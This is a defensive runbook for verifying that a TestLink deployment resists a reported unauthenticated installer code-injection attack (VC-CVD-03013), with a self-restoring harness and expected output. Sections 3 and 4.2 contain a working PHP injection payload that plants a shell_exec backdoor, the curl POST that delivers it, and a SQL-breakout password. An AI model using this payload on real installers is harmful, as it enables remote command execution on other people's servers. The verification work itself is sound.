# VC-CVD-03013 — Installer Attack: Instructions for a (dummy) Attacker

**Purpose:** walk an inexperienced "attacker" through the *reported* unauthenticated
installer attack, step by step, so they can **verify for themselves that this
TestLink deployment is shielded**. Every expectation in this document was
reproduced live on 2026-12-22 against `http://localhost/tl20-git` (see
[Expected result](#expected-result-of-a-12-check-harness-run)).

> **Rules of engagement** — read first
> - This is an **authorized-defense-verification** runbook. Run it only on your
>   own local / isolated test environment.
> - It must **never** be pointed at a production system.
> - The bundled harness (Section 2) is **safe and self-restoring**: it backs up
>   `config_db.inc.php`, uses a throwaway database `tl_atk_<rand8>` and
>   throwaway users, and restores/drops everything on every exit path.
> - The manual path (Section 4) does the same work by hand, so you can also
>   follow it with a browser + MySQL client if you want to.

---

## 1. What the attack was supposed to do

The report (VC-CVD-03013) claimed that an **unauthenticated** visitor could
POST a malicious value into the installer's `tl_loginpassword` field
(`install/installNewDB.php`), which the installer then wrote
**unescaped** into the generated `config_db.inc.php`. Because that file is
included by every app page, the injected PHP code runs on the next request:
remote code execution (RCE).

The attack also chained a second flaw: the installer builds
`CREATE USER ... IDENTIFIED BY '<password>'` without escaping, so a quote in
the password could break out of the SQL string.

**This deployment has three independent shields.** The attacker (you) will hit
all of them:

| # | Shield | Where | What it does to the attack |
|---|--------|-------|----------------------------|
| S1 | `install.lock` | `install/installUtils.php` → `exit_if_install_locked()`, guarded at `install/index.php`, `install/installIntro.php`, `install/installNewDB.php`; checked by `lib/functions/configCheck.php` | On a **finished** install the installer is refused with **403 "TestLink Installer - Locked"** before any SQL; the app meanwhile starts normally. |
| S2 | `var_export()` config writing | `install/installNewDB.php` → `write_config_db()` | Even when the installer *runs* (fresh-install scenario), every value is serialized with `var_export()`: the payload lands in `config_db.inc.php` as an **inert string literal**, not executable code. No RCE. |
| S3 | `prepare_string()` password escape | `install/installUtils.php` → `_mysql_make_user()` | The `CREATE USER ... IDENTIFIED BY '<pw>'` password is escaped with the same ADODB helper as every other value; a quote **cannot break out** of the SQL string. |

### The state model (why S1 and S2 are both needed)

| `config_db.inc.php` | `install/` present | `install.lock` | Installer | App |
|---|---|---|---|---|
| – | – | – | runs (baseline, not configured) | redirects to installer |
| yes | yes | **no** | **runs** (admin must finish) | **503** "Installation not finished" |
| yes | yes | **yes** | **403** "TestLink Installer - Locked" | starts normally |
| yes | no | – | (unreachable) | starts normally (recommended final state) |

An attacker who owns the machine can of course delete the lock; the
*recommended* final state (delete `install/` entirely) makes the attack
surface disappear. The lock's job is to stop **unauthenticated remote**
re-installation while the app is live.

---

## 2. Quick path: one-command shield demo (recommended)

Requirements: PHP 8 with `curl` + `mysqli` extensions, web server + MySQL
reachable as configured by this repo, and the working directory **is the
repo root**.

```bat
php install\tests\vc_cvd_03013_attack.php
```

Point it at a different environment:

```bat
php install\tests\vc_cvd_03013_attack.php --base http://127.0.0.1:8080/tl ^
     --db-host localhost:3307 --db-admin-user root --db-admin-pass secret
```

Flags: `--base`, `--db-host`, `--db-admin-user`, `--db-admin-pass`,
`--no-db-tests` (skip the S3 database part). Exit codes:
`0` = SHIELDED (all checks passed), `1` = at least one shield failed,
`2` = environment error.

### Expected result of a 12-check harness run

This is the **actual output** captured on 2026-12-22 against
`http://localhost/tl20-git` (MySQL on `localhost:3307`):

```text
=====================================================================
VC-CVD-03013 installer attack - live shield demo
base        = http://localhost/tl20-git
db (admin)  = root@localhost:3307  scratch db = tl_atk_ea31863b
rce marker  = VC-RCE-EA31863B
=====================================================================

-- SHIELD 1: install.lock refusal ----------------------------------
  [PASS] S1                     installer refuses (403)  -- HTTP 403
  [PASS] S1b                    no installer processing page  -- no Creating/Dropping/OK! output
  [PASS] S1c                    installNewDB.php refuses (403)  -- HTTP 403

-- SHIELD 2: code-injection payload must stay inert ------------------
  [PASS] S2a                    installer POST answered  -- HTTP 200
  [PASS] S2b                    payload written (attack ran)  -- marker present in config_db.inc.php
  [PASS] S2c                    stored as escaped literal  -- var_export form: define('DB_PASS', 'x\');echo ...');
  [PASS] S2d                    no RCE on /login.php  -- HTTP 200, marker absent
  [PASS] S2e                    no RCE on /index.php  -- HTTP 200, marker absent

-- SHIELD 3: CREATE USER password escape ---------------------------
  [PASS] S3a                    _mysql_make_user succeeded  -- ok - grant assignment
  [PASS] S3b                    literal password (pwn'); --) works  -- quote survived the SQL string
  [PASS] S3c                    breakout fragment (pwn) rejected  -- good

-- cleanup ----------------------------------------------------------
  [PASS] C1                     scratch db + users dropped  -- tl_atk_ea31863b
=====================================================================
RESULT: 12/12 checks passed
VERDICT: SHIELDED - all three defenses held.
```

**If you see `VERDICT: SHIELDED` (exit 0), the system is shielded.** If you
get a `VULNERABLE / CHECK FAILED` line, stop and investigate — read the
failing check's detail, then re-check the code paths listed in the table
above (they may have been reverted).

After the run, confirm the environment is clean:

```bat
php install\tests\check_leftover.php
```

Expected: `scratch DBs left over: (none)`, `leftover users: (none)`,
`RESULT: CLEAN - no leftovers`, and `type config_db.inc.php` shows the
**original** values again (`DB_PASS = 'mysqlroot'` in this repo's dev setup).

---

## 3. The payloads (for the curious)

**Injection payload** sent as `tl_loginpassword` (a fresh random marker is
generated per run so you can't confuse it with old output):

```text
x');echo '<pre>VC-RCE-XXXXXXXX:'.shell_exec('id; hostname').'</pre>';if(isset($_GET['c']))echo shell_exec($_GET['c']);//
```

Shape of the attack: close the PHP string, emit a marker + `shell_exec`, then
add a backdoor keyed on `?c=` so later requests run arbitrary shell commands,
and comment out the remainder.

**What shield S2 stores instead** (this is the real, live-captured line from
`config_db.inc.php` during the run):

```php
define('DB_PASS', 'x\');echo \'<pre>VC-RCE-EA31863B:\'.shell_exec(\'id; hostname\').\'</pre>\';if(isset($_GET[\'c\']))echo shell_exec($_GET[\'c\']);//');
```

That is a single quoted string. When the app includes the file, PHP parses it
as a harmless constant — there is nothing executable. The marker therefore
never appears in any HTTP response.

**What shield S3 issues for the quote-hostile DB password** `pwn'); --`
(real SQL captured from `_mysql_make_user()`):

```sql
CREATE USER 'atkauth_xxxxx' @'localhost' IDENTIFIED WITH caching_sha2_password BY 'pwn\'); --'
```

The quote is backslash-escaped, so the whole `pwn'); --` is the password.
The user authenticates **only** with the full literal string; the breakout
fragment `pwn` is rejected.

---

## 4. Manual path (browser + curl + MySQL), if you want to do it by hand

Do this only on the isolated environment, and only if you are willing to
restore `config_db.inc.php` afterwards (the harness in Section 2 already does
all of it — the manual path is for *understanding*, not for convenience).

### 4.1 Setup (10 minutes)

1. Note the current real config so you can restore it:

   ```bat
   copy config_db.inc.php config_db.inc.php.mine
   ```

2. Check the current lock state:

   ```bat
   if exist install\install.lock (echo LOCKED - you are in the "finished install" state) else (echo NOT-LOCKED)
   ```

   - **NOT-LOCKED** (this repo's current state): the manual POST *will run*
     the installer — you can demonstrate S1 later in 4.6 and S2/S3 in 4.2–4.5.
   - **LOCKED**: the POST in 4.2 is refused immediately (that *is* the demo);
     create the lock-free state only if you intentionally want to run S2.

3. Have a MySQL client that can reach the DB admin account
   (`root` / `mysqlroot` / `localhost:3307` in this repo's dev setup).

### 4.2 Fire the injection POST

The installer is a multi-step form, so first grab a session cookie:

```bat
:: 1) start the installer to get a session
curl -c jar.txt http://localhost/tl20-git/install/index.php -o index.html
curl -b jar.txt -c jar.txt "http://localhost/tl20-git/install/installIntro.php?type=new" -o intro.html
```

Then POST the attack (bash / git-bash):

```bash
curl -b jar.txt -c jar.txt -o response.html -X POST http://localhost/tl20-git/install/installNewDB.php \
  --data-urlencode "databasetype=mysql" \
  --data-urlencode "databasehost=localhost:3307" \
  --data-urlencode "databasename=tl_manual_0001" \
  --data-urlencode "tableprefix=" \
  --data-urlencode "databaseloginname=root" \
  --data-urlencode "databaseloginpassword=mysqlroot" \
  --data-urlencode "tl_loginname=tlmanual" \
  --data-urlencode "tl_loginpassword=x');echo '<pre>MANUAL-RCE:</pre>';if(isset($_GET['c']))echo shell_exec($_GET['c']);//"
```

(`tl_manual_0001` must be an unused database name - the installer creates it;
drop it in 4.7. In cmd.exe, join the same lines with `^` instead of `\`.)

### 4.3 Verify S1 (lock) — expect a refusal

```bat
curl -b jar.txt http://localhost/tl20-git/install/index.php -o locked.html -w "HTTP %{http_code}\n"
```

- **With `install/install.lock` present:** HTTP **403** and the page contains
  `TestLink Installer - Locked`. No `Creating database`, no `Dropping`, no
  `OK!` output. Shield held.
- **Without the lock:** the installer runs (this is the admin's legitimate
  fresh-install flow) and you continue to S2.

### 4.4 Verify S2 (inert payload) — the core check

1. `type config_db.inc.php` — you must see the marker stored as a **quoted
   literal**, i.e. the `DB_PASS` line is one `define(...)` whose value is a
   single string. It must NOT contain a raw, unescaped `');echo` sequence.
2. RCE probe:

   ```bat
   curl http://localhost/tl20-git/login.php?c=hostname -o rce1.html
   curl http://localhost/tl20-git/index.php?c=hostname -o rce2.html
   findstr /i "MANUAL-RCE" rce1.html rce2.html
   ```

   **Shielded:** `FINDSTR: Cannot find MANUAL-RCE` (and no shell output such
   as the OS hostname appears). **Vulnerable:** the marker + `id`/`hostname`
   output appears → stop, this is a real finding, report it.
3. Note: with the lock **absent** the app itself returns **503**
   ("Installation not finished") instead of the normal page — that is the
   *other* half of shield S1 (the app refuses to serve half-configured).
   The RCE probe is still meaningful: a 503 page from `configCheck.php`
   proves no app code executed the payload, and you can re-probe after
   restoring the lock/config.

### 4.5 Verify S3 (CREATE USER escape)

The attack password from 4.2 became the DB password of user `tlmanual`.
Check what the installer actually ran — look in `response.html` for the line

```text
Running.. CREATE USER 'tlmanual' @'localhost' IDENTIFIED WITH caching_sha2_password BY '...'
```

In this deployment the password contains only harmless characters, so for the
*quote* variant use a direct test instead: create a user with the hostile
password `pwn'); --` via the same installer code path and check which password
works. The quickest way is the dedicated regression test (no HTTP needed):

```bat
php install\tests\verify_mysql_make_user_escape.php --host 127.0.0.1 --port 3307 --admin-user root --admin-pass mysqlroot --test-db testlink20
```

**Shielded:** `auth with LITERAL password : YES`, `auth with broken-out
fragment (pwn) : no`, `RESULT: PASS`.

### 4.6 (Optional) Demonstrate S1 on a "finished" install

If you are in the NOT-LOCKED state and want to show the finished-install
refusal: create the lock file (exactly as the installer does on success):

```bat
echo TestLink installer finished on 2026-12-22T00:00:00Z> install\install.lock
```

Then repeat 4.2/4.3 — the POST must now be refused with 403 *before* any
database work, and `GET /login.php` now returns the normal login page
(200/302) instead of 503.

### 4.7 Cleanup (mandatory for the manual path)

```bat
mysql -h 127.0.0.1 -P 3307 -u root -pmysqlroot -e "DROP USER IF EXISTS 'tlmanual'@'localhost'; DROP USER IF EXISTS 'tlmanual'@'127.0.0.1'; DROP DATABASE IF EXISTS tl_manual_<timestamp>;"
copy /Y config_db.inc.php.mine config_db.inc.php
del config_db.inc.php.mine
:: if you created install\install.lock in 4.6 and it did not exist before:
del install\install.lock
```

Verify: `type config_db.inc.php` shows the original values again.

---

## 5. What "shielded" means, precisely (checklist)

A deployment is **shielded against VC-CVD-03013** when all of the following
hold (the harness asserts exactly these):

- [ ] With `config_db.inc.php` **and** `install/install.lock` present,
      `GET /install/index.php` → **403 "TestLink Installer - Locked"**,
      `POST /install/installNewDB.php` → **403**, no SQL executed.
- [ ] With no lock (fresh-install scenario), the injected `tl_loginpassword`
      is stored in `config_db.inc.php` **only** as a `var_export()` string
      literal (the `DB_PASS` line is a single quoted string).
- [ ] The run-specific marker is **absent** from the responses of
      `/login.php?c=hostname` and `/index.php?c=hostname` (no RCE).
- [ ] A user created with the hostile password `pwn'); --` authenticates with
      the **full literal** password and **not** with the fragment `pwn`.
- [ ] After the test: no `tl_atk_%` / `tlx%` / `atkauth_%` database or user
      remains, and `config_db.inc.php` is byte-identical to before.

## 6. Troubleshooting

| Symptom | Likely cause / fix |
|---|---|
| `ENV ERROR: config_db.inc.php not found` | Run from the repo root, or the repo has no configured install yet. |
| `ENV ERROR: php-curl extension missing` | Enable `php_curl` / `php_mysqli` in your CLI `php.ini`. |
| S2 fails with HTTP 500 and no payload in config | The installer aborted early (e.g. bad DB admin credentials in `--db-admin-*`, or no DB on that port). Check `response.html` for `Database Error`. |
| S3 fails with "connect failed after retries" | The DB was momentarily saturated right after the full install; the harness already retries 5×2s. If it persists, check the DB port in `config_db.inc.php` matches `--db-host`. |
| S2d/S2e show a 503 page | Expected in the no-lock state (app side of shield S1). The marker-absent assertion is what matters. |
| Leftover `tl_atk_*` database after a killed run | The harness restores the config even on SIGINT, but a hard kill can skip DB cleanup: `mysql ... -e "DROP DATABASE IF EXISTS tl_atk_<name>; DROP USER IF EXISTS 'tlx...'@'localhost';"` (names are printed at the top of each run). |
| You see the marker in an HTTP response | **Real finding.** Stop, capture evidence, and compare `write_config_db()` in `install/installNewDB.php` against the S2 description (it must use `var_export()` for every value). |

## 7. References

- Code under test: `install/installUtils.php` (`exit_if_install_locked`,
  `_mysql_make_user`), `install/installNewDB.php` (`write_config_db`, lock
  creation on the success path), `lib/functions/configCheck.php` (app-side
  503 check).
- Design + state model: `INSTALL_LOCK.md` (incl. "VulnCheck report
  verification" section with per-remediation evidence).
- Repro harnesses (this repo, committed):
  - `install/tests/vc_cvd_03013_attack.php` — the 12-check live shield demo
    (this document, Section 2).
  - `install/tests/verify_mysql_make_user_escape.php` — S3-only regression
    test, usable independently (Section 4.5).
- Original PoC capture (untracked working dir): `pw-work/poc_code_injection.php`,
  verdict in `pw-work/poc_verdict.txt`.
